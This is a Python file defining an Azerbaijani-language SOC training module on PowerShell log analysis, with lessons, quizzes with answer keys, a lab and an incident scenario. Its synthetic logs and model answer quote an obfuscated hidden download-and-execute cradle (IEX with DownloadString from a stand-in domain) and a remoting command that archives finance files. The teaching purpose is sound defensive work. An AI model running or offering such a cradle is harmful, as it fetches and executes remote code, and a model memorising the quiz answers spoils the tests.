          ["WS-IT-02-dən adm.t.mammadov ilə SRV-SQL-01-ə, tiketlə", "WS-FIN-07-dən svc_backup ilə SRV-FS-01-ə, skriptdə açıq parol", "SCCM serverindən SYSTEM ilə", "Monitorinq agenti"], 1,
          "İstifadəçi iş stansiyası + servis hesabı + açıq parol."),
        Q("q4", "Remoting-in MITRE texnikası hansıdır?", ["T1021.001 RDP", "T1021.006 Windows Remote Management", "T1047 WMI", "T1053.005"], 1,
          "PowerShell Remoting WinRM-dən istifadə edir: T1021.006."),
    ],
)

# ---------------------------------------------------------------- 8. Evasion and hardening

HARDEN = L(
    "ps-evasion-hardening", "Logging-dən yayınma və PowerShell-in sərtləşdirilməsi",
    "Hücumçular PowerShell loglarından xəbərdardır: downgrade, logging-in söndürülməsi, log təmizləmə, AMSI bypass. Bu cəhdlərin çoxu özü iz qoyur. Müdafiə tərəfi isə logları mərkəzləşdirir və PowerShell-in imkanlarını məhdudlaşdırır.",
    [
        S("Yayınma cəhdləri və izləri",
          "Hər cəhdin öz izi var:",
          "Oğru kameranı söndürəndə kamera son kadrda onun əlini çəkir.",
          table=[["Cəhd", "MITRE", "İz"],
                 ["PowerShell 2.0 downgrade", "T1562.010", "400 EngineVersion=2.0, 4104 yoxdur"],
                 ["Script Block Logging-i registry ilə söndürmək", "T1562.002", "Registry dəyişikliyi (Sysmon 13, W7), 4104-də qəfil boşluq"],
                 ["AMSI bypass", "T1562.001", "4104 Warning (AmsiUtils...), Defender hadisələri"],
                 ["Log təmizləmə", "T1070.001", "Security 1102, System 104 (W9)"],
                 ["Logging olmayan host (pwsh, öz runspace-i olan exe)", "T1059.001", "PowerShellCore/Operational; System.Management.Automation.dll-in qeyri-adi proseslərdə yüklənməsi (Sysmon 7)"]]),
        S("Sərtləşdirmə",
          "• Script Block + Module Logging + Transcription, bütün hostlarda; logları SIEM-ə göndərmək.\n"
          "• PowerShell/Operational log ölçüsünü artırmaq (məs. 1 GB serverlərdə, 256–512 MB iş stansiyalarında).\n"
          "• PowerShell 2.0 komponentini silmək.\n"
          "• Constrained Language Mode (AppLocker/WDAC ilə): istifadəçi kontekstində .NET və Add-Type məhdudlaşır.\n"
          "• JEA: adminlərə yalnız lazım olan əmrlər.\n"
          "• WinRM-i yalnız admin şəbəkəsindən; servis hesablarına interaktiv/remote giriş qadağası.\n"
          "• Protected Event Logging: 4104 mətnlərini sertifikatla şifrələmək (sirlərin loglarda açıq qalmaması üçün).",
          "Kameraları artırmaq, arxivi kilidləmək, köhnə qapıları bağlamaq və işçilərə yalnız lazım olan açarları vermək.",
          note="Protected Event Logging həm də 4104/4103-də açıq parolların (W6-dakı kimi) SIEM-ə açıq düşməsinin qarşısını alır, amma SIEM tərəfində deşifrə prosesi lazımdır.", kind="tip"),
        S("Boşluğu tapmaq",
          "Bəzən ən vacib tapıntı \"nə yoxdur\" sualıdır:\n"
          "• 400 var, 4104 yoxdur: downgrade, logging söndürülüb və ya başqa host.\n"
          "• 4688 powershell.exe var, 400 yoxdur: log dolub/təmizlənib (log ölçüsü və oldest event-ə baxın).\n"
          "• Bir hostda 4104 sayı gündə minlərlə, sonra birdən sıfır: siyasət dəyişikliyi.\n"
          "• SIEM-də hostdan hadisə axını kəsilib: agent dayandırılıb.\n"
          "Boşluq tapanda zaman intervalını dəqiq qeyd edin və alternativ mənbələrə (şəbəkə, digər hostlar) keçin.",
          "Kitabda bir neçə səhifənin cırılması: cırılmış yer özü sübutdur."),
    ],
    [
        Q("q1", "Hostda 4688 powershell.exe var, amma Windows PowerShell logunda o vaxt üçün 400 yoxdur. Ən ehtimal olunan səbəb?",
          ["Normal", "Klassik log dolub, təmizlənib və ya hadisələr itib: log xassələrinə və 1102/104-ə baxın", "PowerShell 7", "SCCM"], 1,
          "Hər powershell.exe başlanğıcı 400 yaradır."),
        Q("q2", "4104 mətnlərindəki sirlərin açıq saxlanmasının qarşısını hansı funksiya alır?",
          ["Transcription", "Protected Event Logging", "PSReadLine", "4689"], 1,
          "Protected Event Logging 4104 məzmununu şifrələyir."),
        Q("q3", "Constrained Language Mode nəyə xidmət edir?",
          ["PowerShell-i tam söndürür", "İstifadəçi kontekstində təhlükəli dil imkanlarını (.NET, Add-Type) məhdudlaşdırır", "Logları silir", "WinRM-i açır"], 1,
          "CLM AppLocker/WDAC ilə tətbiq olunur və bir çox hücum skriptini işləməz edir."),
    ],
)

# ---------------------------------------------------------------- 9. Workflow

WORKFLOW = L(
    "ps-workflow", "PowerShell alertini araşdırmaq",
    "PowerShell alertində məqsəd: kim, hansı proses və command line ilə, hansı kodu icra etdi, kod nə etdi (hansı hədəflər, fayllar, hesablar) və hansı qatlar var idi. Üç log və digər mənbələr birlikdə oxunur.",
    [
        S("Addımlar",
          "1. Başlanğıc: 4688 (W5) və ya 400 → HostApplication, EngineVersion, vaxt, PID.\n"
          "2. Kod: eyni vaxt aralığında və eyni prosesdə (Execution ProcessID) 4104-lər; MessageTotal > 1 isə hissələri birləşdirin.\n"
          "3. Qatlar: IEX/ScriptBlock::Create ardınca gələn 4104-lər; encoded command-lar.\n"
          "4. Dəyərlər: 4103 ParameterBinding (URL, kompüter, fayl yolu, hesab).\n"
          "5. Hədəflər: WinRM 6, şəbəkə, uzaq hostun 4624/400/4104-ü.\n"
          "6. Boşluqlar: 2.0, söndürülmüş logging, log ölçüsü.\n"
          "7. Nəticə: MITRE, təsir (hansı məlumat/hesab), tədbirlər.",
          "Danışığın yazısını (4104), protokolu (4103) və qapı jurnalını (400) üst-üstə qoyub hadisəni bərpa etmək.",
          table=[["Sual", "Mənbə / filtr"],
                 ["Hansı command line?", "Windows PowerShell 400 HostApplication"],
                 ["Hansı kod?", "PowerShell/Operational 4104 (Find: açar söz, Level hamısı)"],
                 ["Hansı dəyərlər?", "4103 ParameterBinding"],
                 ["Hara qoşuldu?", "WinRM/Operational 6; 4103 ComputerName"],
                 ["Logging-dən yayındımı?", "400 EngineVersion=2.0"]]),
        S("PowerShell ilə 4104-ləri yığmaq",
          "Bir prosesin bütün script block-larını vaxta görə çıxarmaq (yalnız oxuyur):",
          "Danışığın bütün yazılarını bir sənəddə toplamaq.",
          code="Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104; StartTime='2026-11-18 14:00'} |\n"
               "  Where-Object { $_.ProcessId -eq 8212 } | Sort-Object TimeCreated |\n"
               "  ForEach-Object { '{0}  [{1}]  {2}' -f $_.TimeCreated, $_.LevelDisplayName, $_.Properties[2].Value }"),
        S("Bu hekayədə",
          "W1 → W6 zənciri:\n"
          "• W1: Word → PowerShell -EncodedCommand → upd_sync.exe yüklənir (4104-də açıq mətn).\n"
          "• W2–W4: r.aliyev, Kerberoasting, svc_backup.\n"
          "• W5: upd_sync.exe-nin kəşfiyyat əmrləri, net use svc_backup.\n"
          "• W6: 10:06:58 PowerShell 2.0 downgrade cəhdi, 10:07:05 cradle ilə r.ps1, svc_backup ilə SRV-FS-01-də Finance fayllarının D:\\Backup\\fin_q4.zip-ə arxivlənməsi (T1074.002, T1560.001).\n"
          "Növbəti sual: arxiv çıxarıldımı (exfiltration)? Bunu W7 (Sysmon şəbəkə hadisələri) və SIEM treki cavablandıracaq.",
          "Oğru sənədləri bir çantaya yığıb: indi çantanın binadan çıxarılıb-çıxarılmadığını yoxlamaq lazımdır.",
          note="Arxivin özü sübutdur: onu silməzdən əvvəl IR komandası ilə nüsxəsini götürün və ölçüsünü, yaranma vaxtını qeyd edin.", kind="warn"),
    ],
    [
        Q("q1", "4104-ləri bir prosesə necə bağlamaq olar?", ["İstifadəçi adı ilə", "System bölməsindəki Execution ProcessID (və vaxt) ilə", "ScriptBlockId ilə", "Level ilə"], 1,
          "ProcessID 4688/400-dəki prosesə bağlanır; ScriptBlockId isə bir blokun hissələrini birləşdirir."),
        Q("q2", "Server tərəfdə remoting ilə icra olunan kodu harada axtarırsınız?",
          ["Client-in 4688-ində", "Serverin PowerShell/Operational 4104-ündə (wsmprovhost.exe)", "DC-də", "Proxy-də"], 1,
          "Kod serverdə icra olunur və orada loglanır."),
        Q("q3", "Arxiv faylı tapıldı. Növbəti vacib sual hansıdır?",
          ["Faylın adını dəyişmək", "Arxiv şəbəkədən kənara çıxarılıbmı (exfiltration)?", "Faylı dərhal silmək", "Heç nə"], 1,
          "Staging adətən exfiltration-dan əvvəl gəlir."),
    ],
)

LESSONS = (OVERVIEW, E4104, E4103, CLASSIC, ENCODED, CRADLES, REMOTING, HARDEN, WORKFLOW)

# ---------------------------------------------------------------- Lab on WS-FIN-07 (PowerShell slice)

LAB = (
    T("l1", "events", "10:07 UTC-də PowerShell hansı fayl adını yükləyib icra edib? (faylın adı)",
      "r.ps1: http://cdn-update-sync.example/s/r.ps1 (URL 'ht'+'tp://' kimi bölünüb). Windows PowerShell 400 HostApplication və PowerShell/Operational 4104-də görünür.",
      accept=("r.ps1", "http://cdn-update-sync.example/s/r.ps1", "cdn-update-sync.example/s/r.ps1"),
      hint="Log: Windows PowerShell, Event ID 400, HostApplication.", level="beginner"),
    T("l2", "events", "r.ps1 hansı serverə qoşulub? (kompüter adı)",
      "SRV-FS-01.cdslab.example: Invoke-Command -ComputerName (4104, 4103) və WinRM/Operational 6.",
      accept=("SRV-FS-01", "SRV-FS-01.cdslab.example"), hint="Log: WinRM/Operational, Event ID 6.", level="beginner"),
    T("l3", "events", "Qoşulma üçün hansı hesabın parolu istifadə olunub? (hesab adı)",
      "svc_backup (CDSLAB\\svc_backup): PSCredential obyekti ConvertTo-SecureString ilə açıq paroldan yaradılıb.",
      accept=("svc_backup", "CDSLAB\\svc_backup"), hint="4104 və ya 4103 (New-Object PSCredential).", level="beginner"),
    T("l4", "events", "W1-dəki 08:51 PowerShell sessiyası -EncodedCommand ilə başladılıb. Deşifrə olunmuş kodda faylı hansı cmdlet yükləyir? (cmdlet adı)",
      "Invoke-WebRequest: 08:51:05 4104 (Warning) deşifrə olunmuş mətni göstərir. Base64-ü əl ilə açmağa ehtiyac yoxdur.",
      accept=("Invoke-WebRequest", "iwr"), hint="PowerShell/Operational 4104, 12:51 (yerli vaxt).", level="intermediate"),
    T("l5", "events", "r.ps1 diskə yazılmayıb. Onun mətni niyə loglarda var?",
      "Script Block Logging kompilyasiya olunan hər bloku yazır; IEX ilə icra olunan sətir yeni bir script block-dur və ayrıca 4104 (10:07:06.218) yaradır.",
      options=("Script Block Logging IEX ilə icra olunan kodu da ayrıca 4104 kimi yazır", "Defender faylı karantinə alıb", "Transcript faylındandır", "Proxy logundan götürülüb"),
      correct=0, level="intermediate"),
    T("l6", "events", "r.ps1-in 4104-ü Warning yox, Verbose səviyyəsindədir. Bu nə deməkdir?",
      "Avtomatik Warning yalnız açar sözlərə baxır (Net.WebClient, DownloadString). r.ps1-də belə sözlər yoxdur, amma o, açıq parolla svc_backup kimi remoting edib Finance fayllarını arxivləyir: Verbose zərərsiz demək deyil.",
      options=("Səviyyə açar sözlərə əsaslanır; məzmun zərərlidir, Verbose zərərsiz demək deyil", "Kod zərərsizdir", "Kod icra olunmayıb", "Log xətasıdır"),
      correct=0, level="intermediate"),
    T("l7", "events", "SRV-FS-01-də hansı fayl yaradılmalı idi? (tam yol və ya fayl adı)",
      "D:\\Backup\\fin_q4.zip: Finance paylaşımındakı .xlsx və .pdf fayllarının arxivi (T1560.001, T1074.002). D:\\Backup Backup$ paylaşımıdır (W5).",
      accept=("D:\\Backup\\fin_q4.zip", "fin_q4.zip"), hint="4103 Invoke-Command → ScriptBlock.", level="intermediate"),
    T("l8", "events", "10:06:58-də Windows PowerShell logunda EngineVersion nədir və bu nə deməkdir?",
      "2.0: PowerShell 2.0 downgrade (T1562.010). 2.0 mühərriki 4104/4103 yazmır; həmin 0,6 saniyədə nə edildiyini PowerShell logları göstərmir.",
      options=("2.0: downgrade, bu sessiya üçün script block logging yoxdur", "5.1: normal", "7.4: PowerShell 7", "Versiya göstərilmir"),
      correct=0, level="advanced"),
    T("l9", "events", "2.0 sessiyası SRV-FS-01-ə remoting edibmi? Hansı sübut cavab verir?",
      "Xeyr: WinRM/Operational-da yalnız bir 6 hadisəsi var (10:07:06.415, 5.1 sessiyası, PID 8212). WinRM logu PowerShell versiyasından asılı deyil; 2.0 sessiyası (10:06:58–10:06:59) WS-Man sessiyası yaratmayıb.",
      options=("Xeyr: WinRM 6 yalnız 10:07:06-da, 5.1 sessiyasında var", "Bəli: 400-də görünür", "Bilmək mümkün deyil", "Bəli: 4104-də görünür"),
      correct=0, level="advanced"),
    T("l10", "events", "09:08 UTC-də SYSTEM-in PowerShell sessiyası necə qiymətləndirilməlidir?",
      "Normal: HostApplication CCM\\SystemTemp\\HardwareInventory.ps1, 4104 Path eyni skript, kod yalnız Get-CimInstance və Export-Clixml (inventar), 4103 dəyərləri buna uyğundur. W5-dəki 4688 ilə eyni sessiya.",
      options=("Normal: Configuration Manager inventar skripti (Get-CimInstance, Export-Clixml)", "Hücumçu SYSTEM olub", "Downgrade", "Remoting"),
      correct=0, level="advanced"),
)

# ---------------------------------------------------------------- SOC scenario

_ALERTS = """SIEM alert 1: PowerShell download cradle
  Severity: High     Time: 2026-11-18 10:07 UTC   Host: WS-FIN-07
  Rule: 4104 contains (DownloadString|Invoke-WebRequest) AND IEX
  User: CDSLAB\\a.karimova   PID: 8212

SIEM alert 2: PowerShell remoting from workstation, explicit creds
  Severity: High     Time: 2026-11-18 10:07 UTC   Host: WS-FIN-07
  Rule: WinRM 6 OR 4103 Invoke-Command -Credential, src not jump host
  Target: SRV-FS-01.cdslab.example   Account: svc_backup"""

_CLIENT = """WS-FIN-07 (UTC):
10:06:58  WinPS 400  EngineVersion=2.0
          HostApplication=powershell.exe -Version 2 -NoP -NonI
          -W Hidden -c "IEX (New-Object Net.WebClient)
          .DownloadString('ht'+'tp://cdn-update-sync.example/s/r.ps1')"
10:06:59  WinPS 403  (2.0)
10:07:05  WinPS 400  EngineVersion=5.1, eyni command (-Version 2 yox)
10:07:05  4104 W     IEX ... DownloadString('ht'+'tp://...r.ps1')
10:07:06  4104 V     $pw = ConvertTo-SecureString '<parol>' ...
                     Invoke-Command -ComputerName SRV-FS-01 ...
                       Get-ChildItem D:\\Shares\\Finance -Include
                       *.xlsx,*.pdf | Compress-Archive
                       -DestinationPath D:\\Backup\\fin_q4.zip
10:07:06  WinRM 6    SRV-FS-01.cdslab.example/wsman
10:09:41  WinPS 403  (5.1)"""

_SERVER = """SRV-FS-01 (IR komandasının ilkin baxışı, UTC):
10:07:06  4624 Type 3 svc_backup, Kerberos, 10.20.30.47
10:07:07  WinPS 400 HostName=ServerRemoteHost
          HostApplication=C:\\Windows\\system32\\wsmprovhost.exe
10:07:07  4104  Get-ChildItem ... | Compress-Archive ...
10:09:40  D:\\Backup\\fin_q4.zip  1 284 fayl, 412 MB
Proxy: 10:07:05 GET cdn-update-sync.example/s/r.ps1  200
       10:06:58 həmin URL-ə sorğu yoxdur"""

_CONTEXT = """Kontekst:
  svc_backup: Backup Operators; SRV-FS-01-də lokal admin
    (backup agenti üçün)
  WinRM: bütün serverlərdə açıqdır, firewall məhdudiyyəti yoxdur
  PowerShell 2.0 komponenti bütün iş stansiyalarında quraşdırılıb
  WS-FIN-07 təcridi: hələ icra olunmayıb
  Finance paylaşımı: maaş və müqavilə sənədləri (konfidensial)"""

SOC = Soc(
    title="WS-FIN-07 → SRV-FS-01: PowerShell cradle və remoting",
    brief="18.11.2026, 10:10 UTC. WS-FIN-07-dən iki yeni alert: PowerShell download cradle və iş stansiyasından svc_backup ilə serverə PowerShell remoting. "
          "IR komandası SRV-FS-01-də ilkin yoxlama edib. Tier 2 soruşur: nə icra olundu, hansı məlumat təhlükədədir, 2.0 sessiyası nə edib və nə dərhal edilməlidir?",
    evidence=(("SIEM alertləri", _ALERTS), ("WS-FIN-07 PowerShell logları", _CLIENT), ("SRV-FS-01 və proxy", _SERVER), ("Kontekst", _CONTEXT)),
    tasks=(
        T("s1", "evidence", "Cradle-ın (IEX + DownloadString) MITRE ATT&CK alt texnikasını yazın.",
          "T1059.001 Command and Scripting Interpreter: PowerShell (yükləmə tərəfi T1105).", accept=("T1059.001",)),
        T("s2", "evidence", "WS-FIN-07-dən SRV-FS-01-ə kod icrası hansı alt texnikadır?",
          "T1021.006 Remote Services: Windows Remote Management (svc_backup ilə, T1078.002).", accept=("T1021.006",)),
        T("s3", "evidence", "SRV-FS-01-də nə baş verib?",
          "Finance paylaşımından 1 284 .xlsx/.pdf faylı D:\\Backup\\fin_q4.zip (412 MB) arxivinə yığılıb: Data Staged (T1074.002) və Archive via Utility (T1560.001). Exfiltration hələ təsdiqlənməyib.",
          options=("Finance sənədləri D:\\Backup\\fin_q4.zip-ə arxivlənib (staging); exfiltration hələ təsdiqlənməyib",
                   "Fayllar silinib (ransomware)", "Backup normal işləyib", "Heç nə baş verməyib"), correct=0),
        T("s4", "evidence", "10:06:58-dəki PowerShell 2.0 sessiyası barədə ən düzgün nəticə hansıdır?",
          "Downgrade cəhdi (T1562.010): 2.0 4104 yazmır. Proxy-də 10:06:58-də r.ps1 sorğusu yoxdur və WinRM 6 yalnız 10:07:06-da var: 2.0 sessiyası yükləmə və remoting etməyib (çox güman uğursuz olub), hücumçu 6 saniyə sonra 5.1 ilə təkrarlayıb.",
          options=("Downgrade cəhdi; proxy və WinRM sübutlarına görə yükləmə/remoting etməyib, 5.1 ilə təkrarlanıb",
                   "2.0 sessiyası faylları arxivləyib", "Normal sistem prosesi", "Kifayət qədər məlumat olmadığı üçün nəzərə alınmamalıdır"),
          correct=0),
        T("s5", "evidence", "Obfuskasiya ('ht'+'tp') araşdırmanı necə təsir edir?",
          "Yalnız birinci qatı gizlədir: 400 və 4104 command line-ı göstərir, yüklənən r.ps1 isə ayrıca 4104-də açıq mətnlədir.",
          options=("Az təsir edir: r.ps1-in məzmunu ayrıca 4104-də açıq görünür", "Araşdırmanı tam bloklayır", "4104-ü söndürür", "URL-i tapmaq mümkün deyil"),
          correct=0),
        T("s6", "evidence", "İnsidentin vəziyyəti necə dəyişir?",
          "Critical olaraq qalır və genişlənir: konfidensial Finance məlumatı staging olunub, növbəti addım exfiltration ola bilər; iki host (WS-FIN-07, SRV-FS-01) və svc_backup əhatədədir.",
          options=("Critical: konfidensial məlumat staging olunub, exfiltration riski; SRV-FS-01 əhatəyə daxil",
                   "Low: fayllar serverdə qalıb", "Bağlanmalıdır", "Medium: yalnız iş stansiyası"),
          correct=0),
        T("s7", "evidence", "İlk tədbirlər üçün ən düzgün seçim hansıdır?",
          "WS-FIN-07-ni dərhal təcrid etmək; svc_backup-ı söndürmək (backup ilə koordinasiya); fin_q4.zip-i sübut kimi qoruyub (hash, nüsxə) serverdən şəbəkəyə çıxışını yoxlamaq; "
          "proxy/firewall-da cdn-update-sync.example-i bloklamaq və SRV-FS-01/WS-FIN-07-dən çıxış trafikini (exfiltration) araşdırmaq; WinRM-i admin şəbəkəsinə məhdudlaşdırmaq; PowerShell 2.0-ı silmək; IR eskalasiyası.",
          options=("Təcrid, svc_backup-ın söndürülməsi, arxivin sübut kimi qorunması, C2-nin bloklanması, exfiltration axtarışı, WinRM məhdudiyyəti, PS 2.0-ın silinməsi, IR",
                   "fin_q4.zip-i dərhal silmək və alerti bağlamaq", "Yalnız PowerShell-i bütün kompüterlərdə söndürmək", "Script Block Logging-i söndürmək, çünki parol yazır"),
          correct=0),
    ),
    conclusion="Qısa qeyd yazın: nə icra olundu (MITRE ilə), hansı məlumat təhlükədədir, 2.0 sessiyası barədə nəticəniz və sübutu, ilk tədbirlər.",
    model_answer="10:06:58 UTC WS-FIN-07-də upd_sync.exe PowerShell 2.0 ilə download cradle işə saldı (400 EngineVersion=2.0, 4104 yoxdur; T1562.010). Proxy-də sorğu və WinRM sessiyası olmadığı üçün bu cəhd uğursuz olub.\n"
                 "10:07:05 eyni cradle 5.1 ilə: IEX (New-Object Net.WebClient).DownloadString('ht'+'tp://cdn-update-sync.example/s/r.ps1') (T1059.001, T1105). r.ps1 diskə yazılmayıb, amma 4104-də açıq mətnlədir.\n"
                 "r.ps1 svc_backup-ın açıq parolundan PSCredential yaradıb (parol 4104/4103-də görünür) və Invoke-Command ilə SRV-FS-01-də (T1021.006, T1078.002) D:\\Shares\\Finance-dən 1 284 .xlsx/.pdf faylını D:\\Backup\\fin_q4.zip-ə (412 MB) arxivləyib (T1074.002, T1560.001).\n"
                 "Şiddət: Critical; exfiltration hələ təsdiqlənməyib. Tədbirlər: WS-FIN-07 təcridi, svc_backup söndürülməsi, arxivin sübut kimi qorunması, C2 domeninin bloklanması, çıxış trafikinin araşdırılması, WinRM məhdudiyyəti, PowerShell 2.0-ın silinməsi, IR eskalasiyası.",
    key_points=(
        "Cradle T1059.001 kimi müəyyən edilib və r.ps1-in məzmunu 4104-dən oxunub.",
        "Remoting T1021.006 və svc_backup hesabı ilə əlaqələndirilib.",
        "Finance məlumatının staging-i (fin_q4.zip) və exfiltration riski qeyd olunub.",
        "2.0 downgrade müəyyən edilib və proxy/WinRM sübutları ilə qiymətləndirilib.",
        "Açıq parolun loglarda olması qeyd olunub.",
        "Təcrid, svc_backup, sübut qorunması, C2 bloklanması və exfiltration axtarışı tədbirlərə daxildir.",
    ),
    level="intermediate",
    solution=(
        ("Yanaşma", "Klassik logdan (400: command line, versiya) başlayırıq, sonra PowerShell/Operational-da eyni prosesin 4104 qatlarını və 4103 dəyərlərini oxuyuruq, WinRM 6 ilə hədəfi təsdiqləyirik və server tərəfi sübutlarla nəticəni (arxiv) bağlayırıq. "
                    "Boşluğu (2.0) digər mənbələrlə (proxy, WinRM) qiymətləndiririk."),
        ("Sübutların oxunması", "• 10:06:58 400 EngineVersion=2.0 və 4104 yoxdur: downgrade.\n"
                                "• 10:07:05 400 5.1: eyni command line, -Version 2 olmadan.\n"
                                "• 4104 #1 (Warning): cradle; 4104 #2 (Verbose): r.ps1 açıq mətnlə.\n"
                                "• 4103: ConvertTo-SecureString String=parol, Invoke-Command ComputerName=SRV-FS-01.\n"
                                "• WinRM 6 yalnız bir dəfə, 10:07:06-da.\n"
                                "• Serverdə 4624 svc_backup, wsmprovhost 400, fin_q4.zip 412 MB."),
        ("Tapıntılar", "1. Fileless PowerShell icrası (T1059.001, T1105).\n2. Downgrade cəhdi (T1562.010).\n3. svc_backup ilə WinRM lateral movement (T1021.006, T1078.002).\n"
                       "4. Finance məlumatının staging-i (T1074.002, T1560.001).\n5. Parol 4103/4104-də açıq."),
        ("Tez-tez edilən səhvlər", "• Yalnız Warning 4104-lərə baxıb r.ps1-i (Verbose) qaçırmaq.\n"
                                   "• 2.0 sessiyasını \"görünmür, demək heç nə olmayıb\" və ya \"hər şeyi o edib\" kimi şərh etmək: digər mənbələrlə yoxlanmalıdır.\n"
                                   "• fin_q4.zip-i dərhal silmək: sübut itir, exfiltration analizi çətinləşir.\n"
                                   "• r.ps1-i \"yoxlamaq üçün\" yükləyib icra etmək.\n"
                                   "• Parolu hesabata köçürmək."),
        ("Alternativ izahlar", "• svc_backup-ın qanuni backup işi: backup agenti LNX-BKP-01-dən işləyir, PowerShell remoting və zip arxivi istifadə etmir; iş stansiyasından heç vaxt.\n"
                               "• Admin skripti: admin jump host və admin hesabı olardı, açıq parol və C2 domenindən yükləmə yox."),
        ("Tövsiyə olunan nəticə", "True Positive, Critical. Dərhal: təcrid, svc_backup, arxivin qorunması, C2 bloklanması, exfiltration axtarışı (proxy, firewall, Sysmon 3 — W7), WinRM məhdudiyyəti, PS 2.0-ın silinməsi, IR."),
    ),
)

# ---------------------------------------------------------------- Real-tool tasks

EXT = (
    X("x1", "PowerShell", "Öz kompüterinizdə PowerShell logging vəziyyətini yoxlayın",
      ("Adi PowerShell; log oxumaq üçün admin lazım deyil (PowerShell/Operational istifadəçiyə açıqdır). Bu tapşırıq heç nəyi dəyişmir.",),
      (("cmd", "Get-ItemProperty HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging -ErrorAction SilentlyContinue"),
       ("cmd", "Get-ItemProperty HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging -ErrorAction SilentlyContinue"),
       ("look", "EnableScriptBlockLogging / EnableModuleLogging = 1 varmı? Yoxdursa siyasət təyin olunmayıb."),
       ("cmd", "Get-Date; Get-Process -Id $PID | Select-Object Id, ProcessName"),
       ("cmd", "Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -MaxEvents 10 | Select-Object TimeCreated, Id, LevelDisplayName, ProcessId | Format-Table"),
       ("look", "Öz PID-inizlə 4104 varmı? Siyasət yoxdursa, yalnız 40961/40962 və bəlkə Warning 4104-lər görünəcək."),
       ("cmd", "Get-WinEvent -LogName 'Windows PowerShell' -MaxEvents 4 | Select-Object -First 1 -ExpandProperty Message"),
       ("look", "Son 400 hadisəsində HostApplication və EngineVersion nədir?")),
      "Logging siyasətinin vəziyyəti; öz sessiyanız üçün 400 (HostApplication, EngineVersion) və mümkünsə 4104.",
      ("Script Block və Module Logging vəziyyətini yoxladım", "Öz sessiyamın 400 hadisəsini tapdım", "4104 olub-olmadığını yoxladım"),
      "Öz kompüterinizdə açmaq istəsəniz: gpedit.msc → Administrative Templates → Windows Components → Windows PowerShell. İş kompüterində IT-nin icazəsi olmadan dəyişməyin."),
    X("x2", "PowerShell", "Encoded command yaradın və təhlükəsiz deşifrə edin",
      ("Adi PowerShell. Yalnız zərərsiz Get-Date əmri istifadə olunur.",),
      (("cmd", "$b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Get-Date'))"),
       ("cmd", "$b64"),
       ("look", "Nəticə \"RwBlAHQALQBEAGEAdABlAA==\"-dir: UTF-16LE olduğu üçün hər ikinci baytda \"A\" görünür."),
       ("cmd", "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))"),
       ("look", "Mətn yenidən Get-Date-dir. Bu üsul kodu icra etmədən oxuyur."),
       ("site", "CyberChef-də (gchq.github.io/CyberChef) eyni sətri From Base64 → Decode text (UTF-16LE) ilə açın.")),
      "Base64 ilə UTF-16LE əlaqəsini və kodu icra etmədən deşifrə etməyi öyrənirsiniz.",
      ("Encoded sətri yaratdım", "PowerShell ilə mətnə çevirdim", "CyberChef ilə yoxladım"),
      "Real hadisələrdən götürülmüş encoded command-ları heç vaxt -EncodedCommand ilə icra etməyin; yalnız mətnə çevirin."),
    X("x3", "PowerShell", "PowerShell versiyaları və log ölçüsü",
      ("PowerShell \"Run as administrator\" (optional feature yoxlaması üçün). Yalnız oxuyur.",),
      (("cmd", "$PSVersionTable.PSVersion"),
       ("cmd", "Get-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root | Select-Object FeatureName, State"),
       ("look", "State: Enabled isə downgrade mümkündür; Disabled və ya tapılmırsa yox."),
       ("cmd", "Get-WinEvent -ListLog 'Microsoft-Windows-PowerShell/Operational','Windows PowerShell' | Select-Object LogName, MaximumSizeInBytes, RecordCount, IsEnabled"),
       ("look", "Maksimum ölçü 15 MB-dırsa, aktiv hostda neçə saatlıq hadisə saxlanılır?")),
      "PowerShell versiyası, 2.0 komponentinin vəziyyəti və PowerShell loglarının ölçüsü.",
      ("Versiyanı yoxladım", "PowerShell 2.0 vəziyyətini yoxladım", "Log ölçülərini yoxladım"),
      "2.0-ı silmək öz kompüterinizdə mümkündür (Disable-WindowsOptionalFeature), amma iş kompüterində yalnız IT ilə.", required=False),
)

FAQ = (
    ("4104 ilə 4103 arasında fərq nədir?",
     "4104 kodun mətnini (yazıldığı kimi), 4103 isə icra olunan əmrləri və parametr dəyərlərini (icra anında hesablanmış) göstərir."),
    ("Script Block Logging söndürülüdürsə 4104 heç olmur?",
     "PowerShell 5 şübhəli açar sözlər olan blokları yenə də Warning kimi yazır, amma qalanları yazmır. Tam görünürlük üçün siyasəti açın."),
    ("Encoded command-ı necə oxuyum?",
     "Əvvəl eyni prosesin 4104-ünə baxın: orada artıq açıq mətndir. 4104 yoxdursa, base64-ü UTF-16LE kimi mətnə çevirin — heç vaxt icra etməyin."),
    ("PowerShell 2.0 sessiyasında nə edildiyini necə bilim?",
     "PowerShell logları bunu göstərmir. 400-dəki command line, proses (4688/Sysmon), şəbəkə (proxy, Sysmon 3) və hədəf hostların logları ilə bərpa edin."),
    ("pwsh.exe hadisələri niyə görünmür?",
     "PowerShell 7 PowerShellCore/Operational loguna yazır və öz siyasətləri var; həmin logu da toplayın."),
    ("Bu modulda hücum skriptlərini öyrənirəmmi?",
     "Xeyr. Kod yalnız log-da necə göründüyü və necə aşkarlandığı baxımından izah olunur. Bütün məlumatlar sintetikdir, URL mövcud deyil."),
)

MODULE = TrackModule(
    key="win-powershell", num=6, category="execution",
    title="PowerShell Logging", title_az="PowerShell logları", icon="💠",
    summary="4104 Script Block, 4103 Module Logging, 400/403, encoded command-lar, download cradle-lar, obfuskasiya, remoting, downgrade və logging-in sərtləşdirilməsi.",
    lessons=LESSONS, faq=FAQ, lab=LAB, soc=SOC, ext=EXT, events=WS_FIN_07_POWERSHELL,
    real_tools=(
        ("PowerShell", "Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -MaxEvents 50", "Script block və modul hadisələri"),
        ("PowerShell", "Get-WinEvent -LogName 'Windows PowerShell' -MaxEvents 20", "400/403: command line və versiya"),
        ("PowerShell", "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))", "Encoded command-ı mətnə çevirmək"),
        ("CyberChef", "From Base64 → Decode text (UTF-16LE)", "Base64-ü brauzerdə açmaq"),
    ),
    platform=(("Log Explorer: PowerShell hadisələri", "/logs"), ("MITRE ATT&CK: T1059.001", "/mitre")),
)
